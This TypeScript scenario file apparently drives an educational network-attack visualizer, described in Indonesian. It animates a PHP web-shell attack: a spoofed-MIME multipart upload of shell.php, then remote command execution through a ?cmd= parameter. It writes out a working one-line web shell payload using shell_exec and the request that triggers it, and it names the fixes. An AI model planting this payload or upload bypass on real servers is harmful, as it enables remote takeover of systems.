import type { ScenarioBranch } from "@/types/scenario";

const UPLOAD_HEAD =
  "POST /upload.php HTTP/1.1\nHost: app.example.com\nContent-Type: multipart/form-data; boundary=----FormBoundary7x\nContent-Length: 248";
const UPLOAD_BODY =
  '------FormBoundary7x\nContent-Disposition: form-data; name="avatar"; filename="shell.php"\nContent-Type: image/jpeg\n\n<?php echo shell_exec($_GET["cmd"]); ?>\n------FormBoundary7x--';
const UPLOAD_FULL = `${UPLOAD_HEAD}\n\n${UPLOAD_BODY}`;
const FILE_TOKEN = 'filename="shell.php"';
const PHP_TOKEN = '<?php echo shell_exec($_GET["cmd"]); ?>';
const FILE_IDX = UPLOAD_FULL.indexOf(FILE_TOKEN);
const PHP_IDX = UPLOAD_FULL.indexOf(PHP_TOKEN);

const EXEC_HEAD =
  "GET /uploads/shell.php?cmd=id%20%26%26%20uname%20-a HTTP/1.1\nHost: app.example.com\nUser-Agent: Mozilla/5.0";
const CMD_TOKEN = "?cmd=id%20%26%26%20uname%20-a";
const CMD_IDX = EXEC_HEAD.indexOf(CMD_TOKEN);

export const php2shellAttackBranch: ScenarioBranch = {
  nodes: ["attacker", "internet", "web-server", "app-server"],
  nodeLabels: {
    attacker: { name: "Penyerang", address: "198.51.100.44" },
    internet: { name: "Internet", address: "Jalur Publik" },
    "web-server": { name: "Portal Upload PHP", address: "203.0.113.10" },
    "app-server": { name: "OS Shell Server", address: "10.0.10.20" },
  },
  latency: {
    "attacker-internet": 0.015,
    "internet-web-server": 0.018,
    "web-server-app-server": 0.004,
  },
  steps: [
    {
      index: 0,
      title: "Unggah Payload shell.php (MIME Spoof)",
      summary: "Penyerang menyamarkan skrip PHP sebagai gambar JPEG",
      detail:
        "Penyerang mengirim request multipart ke /upload.php dengan ekstensi shell.php namun mengubah header Content-Type menjadi image/jpeg untuk mengelabui pengecekan naif.",
      killChainPhase: 3,
      focusNodes: ["attacker", "internet", "web-server"],
      nodeStates: {
        attacker: { badge: "UPLOAD .PHP", tone: "attacker" },
      },
      facts: [
        { label: "Endpoint", value: "POST /upload.php" },
        { label: "Trik Bypass", value: "Content-Type: image/jpeg palsu" },
      ],
    },
    {
      index: 1,
      title: "Server Menyimpan Skrip di Webroot",
      summary: "Lokasi /uploads/shell.php dikembalikan ke klien",
      detail:
        "Server gagal memverifikasi magic bytes serta ekstensi file, langsung menyimpan shell.php ke direktori publik /uploads/ dan mengembalikan URL aksesnya.",
      killChainPhase: 3,
      focusNodes: ["web-server", "internet", "attacker"],
      nodeStates: {
        "web-server": { badge: "TERSUSUP", tone: "compromised" },
      },
      facts: [
        { label: "Path Web", value: "/uploads/shell.php" },
        { label: "Celah", value: "Eksekusi PHP aktif di /uploads/" },
      ],
    },
    {
      index: 2,
      title: "Picu Web Shell & Eksekusi Perintah OS",
      summary: "GET /uploads/shell.php?cmd=id mengeksekusi shell",
      detail:
        "Penyerang mengakses URL file yang baru diunggah dengan parameter query ?cmd=. PHP-FPM mengeksekusi shell_exec() langsung di sistem operasi server.",
      killChainPhase: 4,
      focusNodes: ["attacker", "web-server", "app-server"],
      nodeStates: {
        "web-server": { badge: "WEB SHELL", tone: "compromised" },
        "app-server": { badge: "RCE AKTIF", tone: "compromised" },
      },
      facts: [
        { label: "Vektor RCE", value: "shell_exec($_GET['cmd'])" },
        { label: "Hak Akses", value: "www-data (user web)" },
      ],
    },
    {
      index: 3,
      title: "Output Shell Diterima Penyerang",
      summary: "Penyerang memperoleh kontrol perintah jarak jauh",
      detail:
        "Hasil perintah OS (uid, info kernel, dan akses file konfigurasi) dikirim balik melalui respons HTTP, memberi penyerang pijakan penuh untuk persistensi.",
      killChainPhase: 7,
      focusNodes: ["app-server", "web-server", "attacker"],
      nodeStates: {
        attacker: { badge: "SHELL RCE", tone: "attacker" },
        "web-server": { badge: "TERKOMPROMI", tone: "compromised" },
      },
      facts: [
        { label: "Dampak", value: "Remote Code Execution Penuh" },
        { label: "Risiko Lanjut", value: "Curi .env / Pivot Jaringan" },
      ],
    },
  ],
  events: [
    {
      id: "php2shell-atk-1",
      stepIndex: 0,
      type: "packet",
      from: "attacker",
      via: ["internet"],
      to: "web-server",
      tone: "amber",
      packetLabel: "POST /upload.php (shell.php)",
      row: {
        no: 1, timeSec: 0.0, source: "198.51.100.44", destination: "203.0.113.10", protocol: "HTTPS",
        info: 'POST /upload.php multipart filename="shell.php" (image/jpeg)',
        sizeLabel: "412 B", status: "suspicious",
      },
      inspector: {
        kind: "http",
        seenOn: "Penyerang → Portal Upload PHP",
        direction: "request",
        rawHead: UPLOAD_HEAD,
        rawBody: UPLOAD_BODY,
        highlights: [
          ...(FILE_IDX >= 0 ? [{
            start: FILE_IDX, end: FILE_IDX + FILE_TOKEN.length,
            label: "Ekstensi Skrip PHP", tone: "warning" as const,
            explanation: "Nama file berakhiran .php meskipun Content-Type dipalsukan menjadi image/jpeg.",
          }] : []),
          ...(PHP_IDX >= 0 ? [{
            start: PHP_IDX, end: PHP_IDX + PHP_TOKEN.length,
            label: "Payload PHP Web Shell", tone: "danger" as const,
            explanation: "Fungsi shell_exec() mengeksekusi parameter cmd dari URL langsung di shell sistem operasi.",
          }] : []),
        ],
        decodedSections: [
          {
            title: "Analisis Multipart Upload",
            entries: [
              { key: "Filename", value: "shell.php", tone: "red" },
              {
                key: "Content-Type Klien",
                value: "image/jpeg (Spoofed)",
                tone: "amber",
                note: "Header ini dikontrol penuh oleh klien dan tidak boleh dipercaya.",
              },
            ],
          },
        ],
      },
    },
    {
      id: "php2shell-atk-2",
      stepIndex: 1,
      type: "packet",
      from: "web-server",
      via: ["internet"],
      to: "attacker",
      tone: "amber",
      packetLabel: "201 Created (/uploads/shell.php)",
      row: {
        no: 2, timeSec: 0.036, source: "203.0.113.10", destination: "198.51.100.44", protocol: "HTTPS",
        info: '201 Created {"url":"/uploads/shell.php"}',
        sizeLabel: "198 B", status: "suspicious",
      },
    },
    {
      id: "php2shell-atk-3",
      stepIndex: 2,
      type: "packet",
      from: "attacker",
      via: ["internet"],
      to: "web-server",
      tone: "red",
      packetLabel: "GET /uploads/shell.php?cmd=id",
      row: {
        no: 3, timeSec: 0.072, source: "198.51.100.44", destination: "203.0.113.10", protocol: "HTTPS",
        info: "GET /uploads/shell.php?cmd=id%20%26%26%20uname%20-a",
        sizeLabel: "224 B", status: "exploit",
      },
      inspector: {
        kind: "http",
        seenOn: "Penyerang → Portal Upload PHP",
        direction: "request",
        rawHead: EXEC_HEAD,
        highlights: CMD_IDX >= 0 ? [{
          start: CMD_IDX, end: CMD_IDX + CMD_TOKEN.length,
          label: "Perintah OS Jarak Jauh", tone: "danger",
          explanation: "Parameter query cmd diteruskan oleh PHP ke shell sistem untuk menjalankan id && uname -a.",
        }] : [],
      },
    },
    {
      id: "php2shell-atk-4",
      stepIndex: 2,
      type: "packet",
      from: "web-server",
      to: "app-server",
      tone: "red",
      packetLabel: "/bin/sh -c 'id && uname -a'",
      quick: true,
      row: {
        no: 4, timeSec: 0.076, source: "203.0.113.10", destination: "10.0.10.20", protocol: "EXEC",
        info: "php-fpm spawn /bin/sh -c 'id && uname -a'",
        sizeLabel: "96 B", status: "exploit",
      },
    },
    {
      id: "php2shell-atk-5",
      stepIndex: 3,
      type: "packet",
      from: "web-server",
      via: ["internet"],
      to: "attacker",
      tone: "red",
      packetLabel: "200 OK (uid=33(www-data) Linux)",
      row: {
        no: 5, timeSec: 0.112, source: "203.0.113.10", destination: "198.51.100.44", protocol: "HTTPS",
        info: "200 OK uid=33(www-data) gid=33(www-data) Linux ...",
        sizeLabel: "340 B", status: "exploit",
      },
      inspector: {
        kind: "http",
        seenOn: "Portal Upload PHP → Penyerang",
        direction: "response",
        rawHead: "HTTP/1.1 200 OK\nContent-Type: text/html; charset=UTF-8",
        rawBody:
          "uid=33(www-data) gid=33(www-data) groups=33(www-data)\nLinux app-prod-01 6.1.0-cloud #1 SMP x86_64 GNU/Linux",
        highlights: [],
        decodedSections: [
          {
            title: "Bukti Kompromi RCE",
            entries: [
              { key: "User OS", value: "www-data (uid=33)", tone: "red" },
              {
                key: "Dampak",
                value: "Eksekusi perintah sewenang-wenang via PHP Web Shell",
                tone: "red",
              },
            ],
          },
        ],
      },
    },
  ],
  outro: {
    title: "Server Dikuasai via PHP Web Shell",
    subtitle: "Upload tanpa validasi + direktori eksekusi PHP menyebabkan RCE",
    summary:
      "Penyerang melewati filter Content-Type dengan mengunggah shell.php dan langsung mengeksekusi perintah OS dari browser. Aktifkan mode PERTAHANAN di atas untuk melihat cara menutup celah ini.",
    facts: [
      { label: "Akar Masalah", value: "Percaya Content-Type + Webroot Exec" },
      { label: "Perbaikan Kunci", value: "Magic Bytes + Non-Exec /uploads/" },
    ],
  },
};
